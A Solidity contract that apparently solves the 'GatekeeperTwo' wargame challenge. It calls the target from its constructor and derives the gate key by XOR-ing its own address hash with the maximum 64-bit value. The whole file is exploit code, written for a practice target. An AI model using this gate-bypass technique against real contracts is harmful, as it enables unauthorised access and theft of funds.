// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IGatekeeperTwo {
    function enter(bytes8 _gateKey) external returns(bool);
}

contract GateKeeperTwoAttack {
    constructor(address gatekeeper) {
        bytes8 key = bytes8(
            uint64(bytes8(keccak256(abi.encodePacked(address(this))))) ^ type(uint64).max
        );
        IGatekeeperTwo(gatekeeper).enter(key);
    }
}